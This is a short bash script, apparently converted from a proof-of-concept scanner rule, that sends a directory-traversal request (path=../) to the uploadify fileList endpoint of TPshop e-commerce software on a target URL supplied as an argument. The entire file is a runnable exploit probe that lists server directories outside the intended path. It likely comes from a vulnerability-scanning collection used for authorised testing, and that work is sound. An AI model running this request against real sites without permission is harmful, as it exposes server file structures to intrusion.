#!/bin/bash
# Converted from pocs\tpshop-directory-traversal.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/index.php/Home/uploadify/fileList?type=.+&path=../" "Accept-Encoding:deflate"
